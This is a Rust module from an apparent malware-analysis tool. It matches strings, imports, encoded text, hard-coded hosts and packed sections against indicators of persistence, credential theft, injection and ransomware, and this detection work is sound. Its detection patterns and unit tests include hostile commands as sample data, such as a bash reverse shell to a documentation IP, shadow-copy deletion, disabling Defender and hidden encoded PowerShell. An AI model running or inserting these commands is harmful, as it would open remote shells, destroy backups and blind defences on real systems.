//! From raw facts to findings: what do these strings and imports add up to?
//!
//! Every finding is a lead with its evidence attached, never a verdict.
//! Single API calls are mostly innocent, so imports are judged in
//! combinations; strings are matched with patterns specific enough that
//! ordinary software rarely contains them.

use std::collections::HashSet;
use std::net::Ipv4Addr;
use std::sync::LazyLock;

use regex::{Regex, RegexBuilder};
use serde::Serialize;

use super::attack::{self, Technique};
use super::hidden::Hidden;
use super::iocs::{self, Ioc, IocKind, Text};
use super::SectionReport;
use crate::severity::Severity::{self, High, Low, Medium};

#[derive(Debug, Clone, Serialize)]
pub struct Evidence {
    /// File offset, when the evidence is a specific place in the file.
    pub offset: Option<usize>,
    pub text: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    pub id: &'static str,
    pub title: &'static str,
    pub severity: Severity,
    pub technique: Option<Technique>,
    pub why: &'static str,
    pub evidence: Vec<Evidence>,
}

/// More examples than this add length, not information.
const MAX_EVIDENCE: usize = 8;

// ---------------------------------------------------------------- strings

struct Pattern {
    id: &'static str,
    title: &'static str,
    severity: Severity,
    technique: Option<Technique>,
    regex: &'static str,
    why: &'static str,
    ioc: Option<IocKind>,
}

macro_rules! pattern {
    ($id:literal, $title:literal, $sev:expr, $tech:expr, $ioc:expr, $re:literal, $why:literal) => {
        Pattern { id: $id, title: $title, severity: $sev, technique: $tech, ioc: $ioc, regex: $re, why: $why }
    };
}

const PATTERNS: &[Pattern] = &[
    pattern!(
        "run-key",
        "Registry autorun key",
        Medium,
        Some(attack::AUTOSTART),
        Some(IocKind::Registry),
        r"(?:hk[a-z_]+\\)?(?:software\\(?:wow6432node\\)?microsoft\\windows)?\\currentversion\\run(?:once|onceex|services)?(?:\\[\w .-]+|\b)",
        "programs listed under this key start at every logon"
    ),
    pattern!(
        "startup-folder",
        "Startup folder",
        Medium,
        Some(attack::AUTOSTART),
        None,
        r"\\start menu\\programs\\startup",
        "programs in this folder start at every logon"
    ),
    pattern!(
        "winlogon",
        "Winlogon registry key",
        Low,
        Some(attack::WINLOGON),
        None,
        r"\\currentversion\\winlogon\b",
        "can be changed to load code at logon"
    ),
    pattern!(
        "scheduled-task",
        "Creates a scheduled task",
        Medium,
        Some(attack::SCHEDULED_TASK),
        None,
        r"\bschtasks(?:\.exe)?\b.*/create\b",
        "a scheduled task survives reboots"
    ),
    pattern!(
        "cron",
        "Cron directory",
        Medium,
        Some(attack::CRON),
        None,
        r"/etc/cron|/var/spool/cron",
        "jobs placed here run on a schedule"
    ),
    pattern!(
        "systemd",
        "Systemd unit directory",
        Low,
        Some(attack::SYSTEMD),
        None,
        r"/(?:etc|lib|usr/lib)/systemd/system/",
        "units placed here can start at boot"
    ),
    pattern!(
        "ld-preload",
        "Global library preload file",
        Medium,
        Some(attack::LD_PRELOAD),
        None,
        r"/etc/ld\.so\.preload\b",
        "a library listed here is loaded into every program; common in rootkits"
    ),
    pattern!(
        "ssh-keys",
        "SSH authorized_keys",
        Medium,
        Some(attack::SSH_KEYS),
        None,
        r"\.ssh/authorized_keys",
        "adding a key here grants lasting remote access"
    ),
    pattern!(
        "shell-rc",
        "Shell startup file",
        Low,
        Some(attack::SHELL_RC),
        None,
        r"/\.(?:bashrc|bash_profile|zshrc)\b|/etc/profile\.d/",
        "commands added here run in every shell"
    ),
    pattern!(
        "shadow-file",
        "Reads the password hash file",
        Medium,
        Some(attack::SHADOW_FILE),
        None,
        r"^/etc/shadow\b",
        "contains the password hashes of every account"
    ),
    pattern!(
        "lsass",
        "Refers to LSASS",
        Medium,
        Some(attack::LSASS),
        None,
        r"\blsass(?:\.exe|\.dmp)?\b",
        "this process holds logon credentials in memory"
    ),
    pattern!(
        "shadow-copies",
        "Deletes backups",
        High,
        Some(attack::INHIBIT_RECOVERY),
        None,
        r"vssadmin.*delete\s+shadows|shadowcopy.*delete|recoveryenabled\s+no\b|wbadmin\s+delete",
        "ransomware does this to prevent recovery"
    ),
    pattern!(
        "disable-defender",
        "Disables Defender",
        High,
        Some(attack::DISABLE_TOOLS),
        None,
        r"set-mppreference\s.*-disable|add-mppreference\s.*-exclusion",
        "turns off or blinds the antivirus"
    ),
    pattern!(
        "firewall",
        "Changes firewall rules",
        Medium,
        Some(attack::DISABLE_FIREWALL),
        None,
        r"netsh(?:\.exe)?\s+(?:adv)?firewall\s.*(?:\boff\b|disable|add\s+(?:rule|allowedprogram))",
        "opens the host to incoming or outgoing traffic"
    ),
    pattern!(
        "encoded-powershell",
        "Hidden or encoded PowerShell",
        High,
        Some(attack::POWERSHELL),
        None,
        r"powershell(?:\.exe)?\b.*\s-(?:e|ec|enc[a-z]*|w(?:indowstyle)?\s+hidden)\b",
        "hides the command from the user and from logs"
    ),
    pattern!(
        "download-cradle",
        "PowerShell download",
        High,
        Some(attack::POWERSHELL),
        None,
        r"\.download(?:string|file|data)\s*\(|\b(?:iex|invoke-expression)\b.*(?:webclient|webrequest|irm|iwr)",
        "fetches code from the network and runs it"
    ),
    pattern!(
        "reverse-shell",
        "Reverse shell",
        High,
        Some(attack::UNIX_SHELL),
        None,
        r"/dev/tcp/|\b(?:nc|ncat)\s.*-e\s*/bin/|\b(?:ba)?sh\s+-i\s*[>&0-9]",
        "gives a remote host an interactive shell"
    ),
    pattern!(
        "mining-pool",
        "Cryptocurrency mining pool",
        High,
        Some(attack::MINING),
        None,
        r"stratum\+(?:tcp|ssl)://",
        "protocol used only by mining software"
    ),
    pattern!(
        "tor",
        "Tor hidden service",
        Medium,
        Some(attack::MULTI_HOP_PROXY),
        None,
        r"\b(?:[a-z2-7]{16}|[a-z2-7]{56})\.onion\b",
        "hides the location of the server"
    ),
    pattern!(
        "user-writable-exe",
        "Program in a user-writable folder",
        Medium,
        None,
        Some(IocKind::File),
        r"(?:[a-z]:\\[^:*?<>|\x22]*)?(?:\\(?:temp|tmp|appdata|programdata|users\\public)\\|%(?:temp|tmp|appdata|localappdata|public|programdata)%\\)[^:*?<>|\x22]*\.(?:exe|dll|scr|bat|cmd|ps1|vbs|hta)\b",
        "malware drops files here because no admin rights are needed"
    ),
    pattern!(
        "hidden-tmp",
        "Hidden file in a temp folder",
        Medium,
        Some(attack::HIDDEN_FILES),
        Some(IocKind::File),
        r"^/(?:var/tmp|tmp|dev/shm)/(?:[^\s]*/)?\.[a-z0-9_-][^\s]*",
        "a dot-file in a world-writable folder is easy to miss"
    ),
];

/// Hidden sockets that every X11 desktop has in /tmp.
const DESKTOP_SOCKETS: &[&str] = &["/tmp/.X", "/tmp/.ICE-unix", "/tmp/.font-unix"];

static COMPILED: LazyLock<Vec<Regex>> = LazyLock::new(|| {
    PATTERNS.iter().map(|p| RegexBuilder::new(p.regex).case_insensitive(true).build().unwrap()).collect()
});
/// Same patterns as one automaton: most strings match nothing, and this
/// rules them out in a single pass.
static ANY: LazyLock<regex::RegexSet> = LazyLock::new(|| {
    regex::RegexSetBuilder::new(PATTERNS.iter().map(|p| p.regex)).case_insensitive(true).build().unwrap()
});

/// Match string patterns. Returns the findings plus the indicators in them.
pub fn from_strings(texts: &[Text]) -> (Vec<Finding>, Vec<Ioc>) {
    let mut evidence: Vec<Vec<Evidence>> = PATTERNS.iter().map(|_| Vec::new()).collect();
    let mut found: Vec<Ioc> = Vec::new();

    for t in texts {
        for i in &ANY.matches(t.text) {
            let Some(m) = COMPILED[i].find(t.text) else { continue };
            let matched = m.as_str();
            if DESKTOP_SOCKETS.iter().any(|s| matched.starts_with(s)) {
                continue;
            }
            let offset = t.offset + m.start() * t.step;
            if evidence[i].len() < MAX_EVIDENCE && !evidence[i].iter().any(|e| e.text == t.text) {
                evidence[i].push(Evidence { offset: Some(offset), text: t.text.to_string() });
            }
            if let Some(kind) = PATTERNS[i].ioc {
                if !found.iter().any(|x| x.value == matched) {
                    found.push(iocs::new(kind, matched, offset, t.hidden));
                }
            }
        }
    }

    let findings = PATTERNS
        .iter()
        .zip(evidence)
        .filter(|(_, e)| !e.is_empty())
        .map(|(p, evidence)| Finding {
            id: p.id,
            title: p.title,
            severity: p.severity,
            technique: p.technique,
            why: p.why,
            evidence,
        })
        .collect();
    (findings, found)
}

// ---------------------------------------------------------------- imports

/// A behaviour that needs one API from *every* group.
struct Combo {
    id: &'static str,
    title: &'static str,
    severity: Severity,
    technique: Technique,
    groups: &'static [&'static [&'static str]],
    why: &'static str,
}

const COMBOS: &[Combo] = &[
    Combo {
        id: "process-injection",
        title: "Can inject code into another process",
        severity: High,
        technique: attack::INJECTION,
        groups: &[
            &["WriteProcessMemory", "NtWriteVirtualMemory", "NtMapViewOfSection"],
            &[
                "CreateRemoteThread",
                "CreateRemoteThreadEx",
                "NtCreateThreadEx",
                "RtlCreateUserThread",
                "QueueUserAPC",
                "NtQueueApcThread",
                "SetThreadContext",
            ],
        ],
        why: "writes into another process and starts execution there",
    },
    Combo {
        id: "keylogging",
        title: "Can record keystrokes",
        severity: Medium,
        technique: attack::KEYLOGGING,
        groups: &[
            &["GetAsyncKeyState", "SetWindowsHookEx", "GetKeyboardState"],
            &["GetForegroundWindow"],
            &["GetWindowText"],
        ],
        why: "reads keys together with the title of the window being typed in",
    },
    Combo {
        id: "lsass-dump",
        title: "Can dump another process's memory",
        severity: Medium,
        technique: attack::LSASS,
        groups: &[&["MiniDumpWriteDump"], &["OpenProcess", "NtOpenProcess"]],
        why: "the usual way to steal credentials from LSASS; also used by crash reporters",
    },
    Combo {
        id: "dpapi",
        title: "Decrypts saved Windows secrets",
        severity: Low,
        technique: attack::PASSWORD_STORES,
        groups: &[&["CryptUnprotectData"]],
        why: "browser passwords are protected with this API",
    },
    Combo {
        id: "download-file",
        title: "Downloads a file",
        severity: Medium,
        technique: attack::TOOL_TRANSFER,
        groups: &[&["URLDownloadToFile", "URLDownloadToCacheFile"]],
        why: "one call fetches a URL straight to disk; popular in droppers",
    },
    Combo {
        id: "install-service",
        title: "Installs a Windows service",
        severity: Low,
        technique: attack::WINDOWS_SERVICE,
        groups: &[&["CreateService"]],
        why: "a service starts at boot, often as SYSTEM",
    },
    Combo {
        id: "token-privileges",
        title: "Raises its own privileges",
        severity: Low,
        technique: attack::TOKEN,
        groups: &[&["AdjustTokenPrivileges"], &["LookupPrivilegeValue"], &["OpenProcess"]],
        why: "typically enables SeDebugPrivilege before touching other processes",
    },
    Combo {
        id: "debugger-check",
        title: "Checks for a debugger",
        severity: Low,
        technique: attack::DEBUGGER_EVASION,
        // IsDebuggerPresent alone is in every program built with Visual C++.
        groups: &[&["CheckRemoteDebuggerPresent", "NtSetInformationThread"]],
        why: "may behave differently while being analysed",
    },
    Combo {
        id: "process-listing",
        title: "Lists running processes",
        severity: Low,
        technique: attack::PROCESS_DISCOVERY,
        groups: &[&["CreateToolhelp32Snapshot"], &["Process32Next", "Process32First"]],
        why: "used to find a target process or security tools",
    },
];

pub fn from_imports<'a>(names: impl Iterator<Item = &'a str>) -> Vec<Finding> {
    // ANSI and wide variants (CreateServiceA/W) are the same API.
    let present: HashSet<&str> = names.map(|n| n.strip_suffix(['A', 'W']).unwrap_or(n)).collect();

    COMBOS
        .iter()
        .filter_map(|c| {
            let hits: Vec<Vec<&str>> = c
                .groups
                .iter()
                .map(|g| g.iter().copied().filter(|api| present.contains(api)).collect())
                .collect();
            if hits.iter().any(Vec::is_empty) {
                return None;
            }
            Some(Finding {
                id: c.id,
                title: c.title,
                severity: c.severity,
                technique: Some(c.technique),
                why: c.why,
                evidence: vec![Evidence {
                    offset: None,
                    text: format!("imports {}", hits.concat().join(", ")),
                }],
            })
        })
        .collect()
}

// ------------------------------------------------------- hidden & network

pub fn from_hidden(hidden: &[Hidden]) -> Vec<Finding> {
    let group = |xor: bool| -> Vec<Evidence> {
        hidden
            .iter()
            .filter(|h| h.method.starts_with("xor") == xor)
            .take(MAX_EVIDENCE)
            .map(|h| Evidence { offset: Some(h.offset), text: format!("{}: {}", h.method, h.text) })
            .collect()
    };
    let make = |id, title, severity, why, evidence: Vec<Evidence>| {
        (!evidence.is_empty()).then_some(Finding {
            id,
            title,
            severity,
            technique: Some(attack::ENCODED),
            why,
            evidence,
        })
    };
    [
        make(
            "xor-text",
            "Text hidden with XOR",
            High,
            "ordinary software has no reason to hide a URL or command",
            group(true),
        ),
        make(
            "base64-text",
            "Command or URL stored as Base64",
            Medium,
            "keeps it out of a plain strings scan",
            group(false),
        ),
    ]
    .into_iter()
    .flatten()
    .collect()
}

pub fn from_network(iocs: &[Ioc]) -> Vec<Finding> {
    let public = |host: &str| host.parse::<Ipv4Addr>().is_ok_and(iocs::is_public);
    let evidence = |i: &Ioc| Evidence { offset: Some(i.offset), text: i.defanged.clone() };

    let urls: Vec<&Ioc> = iocs
        .iter()
        .filter(|i| i.kind == IocKind::Url && iocs::host_of(&i.value).is_some_and(public))
        .collect();
    let url_hosts: HashSet<&str> = urls.iter().filter_map(|i| iocs::host_of(&i.value)).collect();
    let bare: Vec<&Ioc> = iocs
        .iter()
        .filter(|i| i.kind == IocKind::Ipv4 && public(&i.value) && !url_hosts.contains(&*i.value))
        .collect();

    let mut out = Vec::new();
    if !urls.is_empty() {
        out.push(Finding {
            id: "ip-url",
            title: "Web address using a raw IP",
            severity: Medium,
            technique: Some(attack::WEB_PROTOCOLS),
            why: "legitimate services use domain names; a raw IP avoids DNS logging",
            evidence: urls.iter().take(MAX_EVIDENCE).map(|i| evidence(i)).collect(),
        });
    }
    if url_hosts.len() > 1 {
        let mut hosts: Vec<_> = url_hosts.iter().map(|h| h.replace('.', "[.]")).collect();
        hosts.sort();
        out.push(Finding {
            id: "fallback-hosts",
            title: "Several hard-coded servers",
            severity: Medium,
            technique: Some(attack::FALLBACK),
            why: "backup servers suggest the author expects some to be taken down",
            evidence: vec![Evidence { offset: None, text: hosts.join(", ") }],
        });
    }
    if !bare.is_empty() {
        out.push(Finding {
            id: "hardcoded-ip",
            title: "Hard-coded public IP",
            severity: Low,
            technique: None,
            why: "possible command server",
            evidence: bare.iter().take(MAX_EVIDENCE).map(|i| evidence(i)).collect(),
        });
    }
    out
}

// --------------------------------------------------------------- structure

/// Compressed or encrypted data is close to 8 bits per byte; compiled code
/// stays below about 6.8. Tiny sections are too short to measure.
const PACKED_ENTROPY: f64 = 7.2;
const MIN_PACKED_SIZE: u64 = 4096;

pub fn from_sections(sections: &[SectionReport]) -> Vec<Finding> {
    let evidence = |s: &SectionReport, note: String| Evidence {
        offset: s.offset,
        text: format!("section {} {note}", s.name),
    };
    let packed: Vec<Evidence> = sections
        .iter()
        .filter_map(|s| {
            if s.name.starts_with("UPX") {
                Some(evidence(s, "is named by the UPX packer".into()))
            } else if s.execute && s.size >= MIN_PACKED_SIZE && s.entropy >= PACKED_ENTROPY {
                Some(evidence(s, format!("has entropy {:.2} of 8", s.entropy)))
            } else {
                None
            }
        })
        .collect();
    let writable_code: Vec<Evidence> = sections
        .iter()
        .filter(|s| s.write && s.execute)
        .map(|s| evidence(s, "is writable and executable".into()))
        .collect();

    let mut out = Vec::new();
    if !packed.is_empty() {
        out.push(Finding {
            id: "packed",
            title: "Packed or encrypted code",
            severity: Medium,
            technique: Some(attack::PACKING),
            why: "the real program is unpacked at run time, so other results may be incomplete",
            evidence: packed,
        });
    }
    if !writable_code.is_empty() {
        out.push(Finding {
            id: "writable-code",
            title: "Code that can rewrite itself",
            severity: Low,
            technique: None,
            why: "compilers keep code read-only; unpacking stubs need it writable",
            evidence: writable_code,
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(text: &str) -> Vec<&'static str> {
        from_strings(&[Text { text, offset: 0, step: 1, hidden: None }]).0.iter().map(|f| f.id).collect()
    }

    #[test]
    fn recognises_malicious_commands() {
        for (text, id) in [
            (r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "run-key"),
            (r"C:\Users\x\Start Menu\Programs\Startup", "startup-folder"),
            ("vssadmin.exe Delete Shadows /all /quiet", "shadow-copies"),
            ("bcdedit /set {default} recoveryenabled No", "shadow-copies"),
            ("powershell -nop -w hidden -enc SQBFAFgA", "encoded-powershell"),
            ("Set-MpPreference -DisableRealtimeMonitoring $true", "disable-defender"),
            ("netsh advfirewall set allprofiles state off", "firewall"),
            ("bash -i >& /dev/tcp/198.51.100.1/443 0>&1", "reverse-shell"),
            ("stratum+tcp://pool.example:3333", "mining-pool"),
            (r"%TEMP%\update.exe", "user-writable-exe"),
            ("/var/tmp/.cache-update", "hidden-tmp"),
            ("schtasks /create /tn x /tr y", "scheduled-task"),
        ] {
            assert!(ids(text).contains(&id), "{text} gave {:?}", ids(text));
        }
    }

    #[test]
    fn leaves_ordinary_strings_alone() {
        for text in [
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\RuntimeBroker",
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer",
            "powershell.exe",
            "powershell -File build.ps1",
            "/tmp/.X11-unix/X0",
            "/tmp/build.log",
            "/etc/locale.conf",
            "/usr/share/dict/words",
            r"C:\Program Files\App\app.exe",
            "delete shadows from image",
        ] {
            assert!(ids(text).is_empty(), "{text} gave {:?}", ids(text));
        }
    }

    #[test]
    fn injection_needs_both_halves() {
        assert!(from_imports(["WriteProcessMemory", "VirtualAllocEx"].into_iter()).is_empty());
        let f = from_imports(["WriteProcessMemory", "CreateRemoteThread"].into_iter());
        assert_eq!(f[0].id, "process-injection");
        assert_eq!(f[0].severity, High);
    }

    #[test]
    fn ansi_and_wide_apis_are_the_same() {
        for name in ["URLDownloadToFileA", "URLDownloadToFileW"] {
            assert_eq!(from_imports([name].into_iter())[0].id, "download-file");
        }
    }

    #[test]
    fn packing_needs_high_entropy_executable_section() {
        let section = |execute, entropy| SectionReport {
            name: ".x".into(),
            offset: Some(0),
            size: 10_000,
            entropy,
            read: true,
            write: false,
            execute,
        };
        assert_eq!(from_sections(&[section(true, 7.9)])[0].id, "packed");
        assert!(from_sections(&[section(true, 6.4)]).is_empty());
        // Compressed images and icons are normal in data sections.
        assert!(from_sections(&[section(false, 7.9)]).is_empty());
    }
}
